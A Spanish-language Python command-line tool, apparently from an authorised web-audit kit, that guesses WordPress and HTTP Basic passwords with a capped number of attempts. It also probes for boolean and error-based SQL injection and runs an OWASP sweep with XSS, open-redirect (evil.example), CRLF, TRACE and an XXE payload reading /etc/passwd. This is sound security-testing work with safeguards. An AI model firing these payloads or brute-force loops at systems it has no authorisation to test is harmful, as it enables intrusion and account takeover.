#!/usr/bin/env python3
"""Pruebas web acotadas para cuentas y formularios autorizados."""

from i18n import t
from ui_segura import url_publica
import argparse
import http.cookiejar
import os
from pathlib import Path
import pwd
import time
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode, urlsplit, urlunsplit, parse_qsl
from urllib.request import HTTPCookieProcessor, HTTPRedirectHandler, Request, build_opener


class SinRedireccion(HTTPRedirectHandler):
    def redirect_request(self, request, fp, code, msg, headers, newurl):
        return None


def validar_url(url):
    partes = urlsplit(url)
    if partes.username or partes.password or partes.fragment:
        raise ValueError((t('web.validar_url.invalid_url', 'URL con credenciales o fragmento no admitida')))
    if partes.scheme == "https" and partes.hostname:
        return url
    if partes.scheme == "http" and partes.hostname in {"127.0.0.1", "localhost", "::1"}:
        return url
    raise ValueError((t('web.validar_url.insecure_url', 'usa HTTPS o HTTP en localhost')))


def consultar(opener, url, datos=None):
    peticion = Request(url, data=datos, headers={"User-Agent": "kit-auditoria-claves/1.0"})
    try:
        respuesta = opener.open(peticion, timeout=20)
    except HTTPError as exc:
        respuesta = exc
    cuerpo = respuesta.read(65536)
    estado, cabeceras = respuesta.status, respuesta.headers
    respuesta.close()
    return estado, cabeceras, cuerpo


def candidatos(ruta, maximo):
    with Path(ruta).open(encoding="utf-8") as archivo:
        for linea in archivo:
            candidato = linea.rstrip("\r\n")
            if candidato and not candidato.startswith("#") and len(candidato) <= 128:
                yield candidato
                maximo -= 1
                if maximo == 0:
                    return


def ruta_lista(ruta):
    ruta = str(ruta)
    if ruta.startswith("~/") and os.geteuid() == 0 and os.environ.get("SUDO_USER"):
        try:
            return Path(pwd.getpwnam(os.environ["SUDO_USER"]).pw_dir) / ruta[2:]
        except KeyError as exc:
            raise ValueError((t('web.ruta_lista.missing_sudo_user', 'usuario original de sudo no encontrado'))) from exc
    return Path(ruta).expanduser()


def login(url, usuario, lista, limite, seco=False, pausa=1):
    validar_url(url)
    lista = ruta_lista(lista)
    if not 1 <= limite <= 50:
        raise ValueError((t('web.login.invalid_limit', '--limite-intentos debe estar entre 1 y 50')))
    if not usuario or len(usuario) > 64 or "\n" in usuario or "\r" in usuario:
        raise ValueError((t('web.login.invalid_user', 'indica un usuario válido')))
    if not Path(lista).is_file():
        raise ValueError((t('web.login.missing_candidates', 'lista de candidatos no encontrada')))
    if seco:
        print(('Plan: ' + t('web.login.plan', 'hasta {value} primeros candidatos válidos de la lista en {detail}; sin guardar candidatos', value=limite, detail=url_publica(url))))
        return 0
    cookies = http.cookiejar.CookieJar()
    opener = build_opener(HTTPCookieProcessor(cookies), SinRedireccion())
    try:
        estado, _, _ = consultar(opener, url)
    except (URLError, TimeoutError) as exc:
        print((t('web.login.form_error', 'No se pudo cargar el formulario: {value}', value=exc)))
        return 3
    if estado != 200:
        print((t('web.login.form_http_error', 'La página de acceso respondió HTTP {value}; no se enviaron intentos', value=estado)))
        return 3
    hechos = 0
    for candidato in candidatos(lista, limite):
        datos = urlencode({"log": usuario, "pwd": candidato, "wp-submit": "Log In",
                           "testcookie": "1", "redirect_to": "/wp-admin/"}).encode()
        try:
            estado, _, _ = consultar(opener, url, datos)
        except (URLError, TimeoutError) as exc:
            print((t('web.login.connection_error', 'Error de conexión en el intento {value}; estado desconocido: {detail}', value=hechos + 1, detail=exc)))
            return 3
        hechos += 1
        if any(cookie.name.startswith("wordpress_logged_in_") for cookie in cookies):
            if os.environ.get("AUDITOR_MOSTRAR_SECRETOS") == "1":
                print((t('web.login.password_success', 'Acceso confirmado tras {attempts} intentos; contraseña:', attempts=hechos) + " " + candidato))
            else:
                print((t('web.login.hidden_candidate', 'Acceso confirmado tras {value} intentos; candidato oculto (--mostrar-secretos para verla)', value=hechos)))
            return 0
        if estado in {403, 429}:
            print((t('web.login.control_observed', 'Control o bloqueo observado: HTTP {value} tras {detail} intentos', value=estado, detail=hechos)))
            return 0
        if estado not in {200, 301, 302, 303}:
            print((t('web.login.unexpected_response', 'Respuesta inesperada HTTP {value}; se detiene la prueba', value=estado)))
            return 3
        if hechos < limite:
            time.sleep(pausa)
    unidad = (t('web.login.attempt_singular', 'intento')) if hechos == 1 else (t('web.login.attempt_plural', 'intentos'))
    print((t('web.login.no_access', 'Sin acceso confirmado en {value} {detail}; no demuestra ausencia de protección', value=hechos, detail=unidad)))
    return 1


def url_con_parametro(url, nombre, valor):
    partes = urlsplit(url)
    pares = [(k, v) for k, v in parse_qsl(partes.query, keep_blank_values=True) if k != nombre]
    pares.append((nombre, valor))
    return urlunsplit((partes.scheme, partes.netloc, partes.path, urlencode(pares), ""))


def sqli(url, parametro, valor, indicador, seco=False):
    validar_url(url)
    if not parametro or not indicador or len(parametro) > 64 or len(valor) > 128 or len(indicador) > 128:
        raise ValueError((t('web.sqli.missing_parameters', 'indica --param y --indicador')))
    if seco:
        print(('Plan: ' + t('web.sqli.plan', 'tres consultas GET al formulario {value}; parámetro={detail}; sin extraer datos', value=url_publica(url), detail=parametro)))
        return 0
    opener = build_opener(SinRedireccion())
    pruebas = (valor, valor + "' AND '1'='1", valor + "' AND '1'='2")
    observaciones = []
    for prueba in pruebas:
        try:
            estado, _, cuerpo = consultar(opener, url_con_parametro(url, parametro, prueba))
        except (URLError, TimeoutError) as exc:
            print((t('web.sqli.connection_error', 'Error de conexión: {value}', value=exc)))
            return 3
        if estado != 200:
            print((t('web.sqli.http_inconclusive', 'Respuesta HTTP {value}; resultado inconcluyente', value=estado)))
            return 3
        observaciones.append(indicador.encode() in cuerpo)
    if observaciones == [True, True, False]:
        print((t('web.sqli.boolean_difference', 'Diferencia compatible con SQLi booleana; requiere confirmación manual')))
        return 0
    print((t('web.sqli.boolean_absent', 'No se observó el patrón de SQLi booleana; resultado inconcluyente')))
    return 1


def basic(url, usuario, lista, limite, seco=False, pausa=1):
    """Fuerza bruta acotada contra autenticación HTTP Basic."""
    validar_url(url)
    lista = ruta_lista(lista)
    if not 1 <= limite <= 200:
        raise ValueError((t('web.basic.invalid_limit', '--limite-intentos debe estar entre 1 y 200')))
    if not usuario or len(usuario) > 64 or "\n" in usuario or "\r" in usuario:
        raise ValueError((t('web.basic.invalid_user', 'indica un usuario válido')))
    if not lista.is_file():
        raise ValueError((t('web.basic.missing_candidates', 'lista de candidatos no encontrada')))
    if seco:
        print(('Plan: ' + t('web.basic.plan', 'hasta {value} candidatos contra HTTP Basic de {detail} como {extra}; sin guardar candidatos', value=limite, detail=url_publica(url), extra=usuario)))
        return 0
    import base64
    opener = build_opener(SinRedireccion())

    def consultar(credencial=None):
        headers = {"User-Agent": "kit-auditoria-claves/1.0"}
        if credencial is not None:
            headers["Authorization"] = f"Basic {credencial}"
        peticion = Request(url, headers=headers)
        try:
            respuesta = opener.open(peticion, timeout=20)
            estado = respuesta.status
            cabeceras = respuesta.headers
            respuesta.close()
            return estado, cabeceras
        except HTTPError as exc:
            estado, cabeceras = exc.code, exc.headers
            exc.close()
            return estado, cabeceras
        except (URLError, TimeoutError) as exc:
            print((t('web.consultar.connection_error', 'Error de conexión; estado desconocido: {value}', value=exc)))
            return None

    # Comprobar el reto sin enviar una credencial de autenticación.
    sonda = consultar()
    if sonda is None:
        return 3
    estado_sonda, cabeceras = sonda
    if estado_sonda != 401 or "basic" not in cabeceras.get("WWW-Authenticate", "").lower():
        print((t('web.basic.no_challenge', 'El recurso respondió {value} sin un reto HTTP Basic; test no aplicable', value=estado_sonda)))
        return 3
    hechos = 0
    for candidato in candidatos(lista, limite):
        credencial = base64.b64encode(f"{usuario}:{candidato}".encode()).decode()
        respuesta = consultar(credencial)
        if respuesta is None:
            return 3
        estado, _ = respuesta
        hechos += 1
        if estado == 401:
            if hechos < limite:
                time.sleep(pausa)
            continue
        if estado in {403, 407}:
            print((t('web.basic.http_restriction', 'Control o restricción HTTP {value}; resultado inconcluyente', value=estado)))
            return 3
        if estado == 429:
            print((t('web.basic.rate_limit', 'Bloqueado por límite de peticiones (429) tras {value} intentos; resultado inconcluyente', value=hechos)))
            return 3
        if 500 <= estado <= 599:
            print((t('web.basic.server_error', 'Error del servidor ({value}) en el intento {detail}; resultado inconcluyente', value=estado, detail=hechos)))
            return 3
        if 300 <= estado <= 399:
            print((t('web.basic.redirect', 'Redirección ({value}) tras {detail} intentos: posible acceso pero requiere confirmación manual; no se declara éxito', value=estado, detail=hechos)))
            return 3
        if 200 <= estado <= 299:
            if os.environ.get("AUDITOR_MOSTRAR_SECRETOS") == "1":
                print((t('web.basic.password_success', 'Acceso HTTP Basic confirmado tras {attempts} intentos; contraseña:', attempts=hechos) + " " + candidato))
            else:
                print((t('web.basic.hidden_candidate', 'Acceso HTTP Basic confirmado tras {value} intentos; candidato oculto (--mostrar-secretos para verla)', value=hechos)))
            return 0
        print((t('web.basic.unexpected_status', 'Estado inesperado {value} tras {detail} intentos; resultado inconcluyente', value=estado, detail=hechos)))
        return 3
    unidad = (t('web.basic.attempt_singular', 'intento')) if hechos == 1 else (t('web.basic.attempt_plural', 'intentos'))
    print((t('web.basic.no_access', 'Sin acceso en {value} {detail}; no demuestra que la contraseña sea fuerte', value=hechos, detail=unidad)))
    return 1


FIRMAS_SQL = ("you have an error in your sql syntax",
              "warning: mysql", "mysqli_sql_exception", "pg_query()",
              "sqlite3::sqlexception", "sqlstate[", "odbc sql server driver",
              "quoted string not properly terminated")
SENSIBLE = (("tarjeta de crédito", r"\b(?:\d{4}[- ]){3}\d{4}\b"),
            ("clave AWS", r"\bAKIA[0-9A-Z]{16}\b"),
            ("private key", r"-----BEGIN (?:RSA |EC )?PRIVATE KEY-----"))



def _finding_label(label):
    if label == "HALLAZGO":
        return t('web.owasp.finding_label', 'HALLAZGO')
    return label


def _sensitive_label(label):
    if label == 'tarjeta de crédito':
        return t('web.sensitive.credit_card', 'tarjeta de crédito')
    if label == 'clave AWS':
        return t('web.sensitive.aws_key', 'clave AWS')
    return label

def owasp(url, parametro=None, xml_url=None, seco=False):
    """Barrido OWASP rápido y acotado (~20 peticiones): cabeceras de
    seguridad, cookies, listados y ficheros expuestos, XSS reflejado,
    SQLi por error, open redirect, CRLF, método TRACE y datos sensibles
    en la portada. Inspirado en el top-10 de frohrer.com y sus scripts;
    sin falsas garantías: cada hallazgo es una pista a confirmar."""
    partes = urlsplit(url)
    if partes.scheme not in {"http", "https"} or not partes.hostname:
        raise ValueError((t('web.owasp.invalid_url', '--url debe ser http(s)://host[/ruta]')))
    if seco:
        print(('Plan: ' + t('web.owasp.plan', 'barrido OWASP de ~20 GET/POST acotados contra {value}: cabeceras, cookies, .git/.env/robots, listado de directorios, XSS reflejado, SQLi por error, open redirect, CRLF, TRACE, datos sensibles', value=url_publica(url))) + ((' ' + t('web.owasp.xxe_suffix', 'y XXE en --xml-url')) if xml_url else ""))
        return 0
    opener = build_opener(SinRedireccion, HTTPCookieProcessor())
    hallazgos = 0

    def avisa(grado, texto):
        nonlocal hallazgos
        if grado == "HALLAZGO":
            hallazgos += 1
        print(f"{_finding_label(grado)}: {texto}")

    estado, cab, cuerpo = consultar(opener, url)
    base = f"{partes.scheme}://{partes.netloc}"
    cuerpo_txt = cuerpo.decode("utf-8", "replace")
    avisa("info", (t('web.owasp.fingerprint', 'GET {value} -> {detail} (server: {extra})', value=url_publica(url), detail=estado, extra=cab.get('Server') or t('web.owasp.hidden_server', 'oculto'))))
    if "Index of /" in cuerpo_txt[:400]:
        avisa("HALLAZGO", (t('web.owasp.directory_listing', 'listado de directorios activo en la portada')))
    cab_low = {k.lower(): v for k, v in cab.items()}
    if partes.scheme == "https":
        if "strict-transport-security" not in cab_low:
            avisa("HALLAZGO", (t('web.owasp.missing_hsts', 'HTTPS sin HSTS (Strict-Transport-Security)')))
    if not any(x in cab_low for x in ("x-frame-options", "content-security-policy")):
        avisa("HALLAZGO", (t('web.owasp.clickjacking', 'sin X-Frame-Options ni CSP: clickjacking posible')))
    if "x-content-type-options" not in cab_low:
        avisa("info", (t('web.owasp.mime_sniffing', 'sin X-Content-Type-Options: sniffing MIME posible')))
    for cookie in cab.get_all("Set-Cookie") or []:
        faltan = [f for f, ok in (("HttpOnly", "httponly" in cookie.lower()),
                                  ("Secure", "secure" in cookie.lower()),
                                  ("SameSite", "samesite" in cookie.lower()))
                  if not ok]
        if faltan and "=" in cookie and cookie.split("=")[1].strip(";"):
            avisa("HALLAZGO", (t('web.owasp.cookie_flags', "cookie '{value}' sin {detail}", value=cookie.split('=')[0], detail=', '.join(faltan))))
    for ruta_prueba, firma in (("/.git/config", "[core]"),
                               ("/.env", "="),
                               ("/composer.json", '"require"')):
        e2, _, c2 = consultar(opener, base + ruta_prueba)
        if e2 == 200 and firma in c2.decode("utf-8", "replace"):
            avisa("HALLAZGO", (t('web.owasp.exposed_path', '{value} accesible (revisa qué fuga)', value=ruta_prueba)))
    e2, _, c2 = consultar(opener, base + "/robots.txt")
    if e2 == 200:
        desallow = [l.split(":", 1)[1].strip()
                    for l in c2.decode("utf-8", "replace").splitlines()
                    if l.lower().startswith("disallow") and ":" in l]
        if desallow:
            avisa("info", (t('web.owasp.robots_disclosure', 'robots.txt delata rutas:') + ' ') + ", ".join(desallow[:6]))
    marcador = "kitxss9f3"
    for nombre in ([parametro] if parametro else ("id", "q", "page")):
        prueba = f"{url}{'&' if '?' in url else '?'}{nombre}={marcador}%3C%71%3E"
        e2, _, c2 = consultar(opener, prueba)
        texto = c2.decode("utf-8", "replace")
        if marcador + "<q>" in texto:
            avisa("HALLAZGO", (t('web.owasp.reflected_xss', 'XSS reflejado SIN escapar en ?{value} (marcador con <q> literal)', value=nombre)))
            break
        if marcador in texto:
            avisa("info", (t('web.owasp.escaped_reflection', '?{value} refleja pero escapa el HTML', value=nombre)))
    e2, _, c2 = consultar(opener, f"{url}{'&' if '?' in url else '?'}"
                          f"{'id' if '?' not in url else parametro or 'id'}=1%27")
    texto = c2.decode("utf-8", "replace").lower()
    for firma in FIRMAS_SQL:
        if firma in texto:
            avisa("HALLAZGO", (t('web.owasp.sqli_indicator', 'SQLi probable: el apóstrofo disparó «{value}»', value=firma)))
            break
    e2, loc, _ = consultar(opener, f"{url}{'&' if '?' in url else '?'}"
                           f"next={base.replace('http', 'http', 1)}"
                           ".kit-redirect.test%2f%2f@evil.example")
    if e2 in (301, 302, 303, 307, 308) and "evil.example" in (loc.get("Location") or ""):
        avisa("HALLAZGO", (t('web.owasp.open_redirect', 'open redirect: el parámetro next= saca del dominio')))
    e2, cab3, _ = consultar(opener, base + "/kit%0d%0aKitCRLF-marker")
    if any("KitCRLF-marker" in str(v) for v in cab3.values()):
        avisa("HALLAZGO", (t('web.owasp.crlf_injection', 'inyección CRLF en cabeceras (ruta reflejada)')))
    peticion = Request(base, data=b"", method="TRACE")
    try:
        e2, _, c2 = opener.open(peticion, timeout=15).status, None, None
    except HTTPError as exc:
        e2 = exc.code
    except URLError:
        e2 = 0
    if e2 == 200:
        avisa("HALLAZGO", (t('web.owasp.trace_enabled', 'método TRACE habilitado (XST / robo de cookies)')))
    for nombre, patron in SENSIBLE:
        import re as _re
        if _re.search(patron, cuerpo_txt):
            avisa("HALLAZGO", (t('web.owasp.sensitive_data', 'portada con posible {value} en claro', value=_sensitive_label(nombre))))
    if xml_url:
        xxe = ('<?xml version="1.0"?><!DOCTYPE k [<!ENTITY xxe SYSTEM '
               '"file:///etc/passwd">]><k>&xxe;</k>').encode()
        peticion = Request(xml_url, data=xxe, method="POST",
                           headers={"Content-Type": "application/xml"})
        try:
            respuesta = opener.open(peticion, timeout=20)
            texto = respuesta.read(65536).decode("utf-8", "replace")
        except HTTPError as exc:
            texto = exc.read(65536).decode("utf-8", "replace")
        if "root:x:" in texto:
            avisa("HALLAZGO", (t('web.owasp.xxe_detected', 'XXE en {value}: /etc/passwd reflejado', value=xml_url)))
    print((t('web.owasp.summary', 'total: {value} hallazgos (cada uno es pista, no sentencia; confírmalos a mano)', value=hallazgos)))
    return 0 if hallazgos else 1


def main():
    parser = argparse.ArgumentParser(description=t('web.main.description', 'Pruebas web acotadas para cuentas y formularios autorizados.'))
    sub = parser.add_subparsers(dest="accion", required=True)
    wp = sub.add_parser("web-login")
    wp.add_argument("--url", required=True)
    wp.add_argument("--usuario", required=True)
    wp.add_argument("--wl", default=str(Path(__file__).with_name("examples") /
                                         "candidatos_web_ficticios.txt"))
    wp.add_argument("--limite-intentos", type=int, default=3)
    wp.add_argument("--dry-run", action="store_true")
    sql = sub.add_parser("web-sqli")
    sql.add_argument("--url", required=True)
    sql.add_argument("--param", required=True)
    sql.add_argument("--valor", required=True)
    sql.add_argument("--indicador", required=True)
    sql.add_argument("--dry-run", action="store_true")
    ow = sub.add_parser("web-owasp")
    ow.add_argument("--url", required=True)
    ow.add_argument("--param", help=(t('web.main.parameter_help', 'parámetro a sondear para XSS/SQLi (por defecto id, q, page)')))
    ow.add_argument("--xml-url", help=(t('web.main.xml_help', 'endpoint XML para la prueba XXE')))
    ow.add_argument("--dry-run", action="store_true")
    bas = sub.add_parser("web-basic")
    bas.add_argument("--url", required=True)
    bas.add_argument("--usuario", required=True)
    bas.add_argument("--wl", default=str(Path(__file__).with_name("examples") /
                                         "candidatos_web_ficticios.txt"))
    bas.add_argument("--limite-intentos", type=int, default=3)
    bas.add_argument("--dry-run", action="store_true")
    args = parser.parse_args()
    try:
        if args.accion == "web-owasp":
            return owasp(args.url, args.param, args.xml_url, args.dry_run)
        if args.accion == "web-login":
            return login(args.url, args.usuario, args.wl, args.limite_intentos, args.dry_run)
        if args.accion == "web-basic":
            return basic(args.url, args.usuario, args.wl, args.limite_intentos, args.dry_run)
        return sqli(args.url, args.param, args.valor, args.indicador, args.dry_run)
    except (OSError, ValueError) as exc:
        parser.error(str(exc))


if __name__ == "__main__":
    raise SystemExit(main())
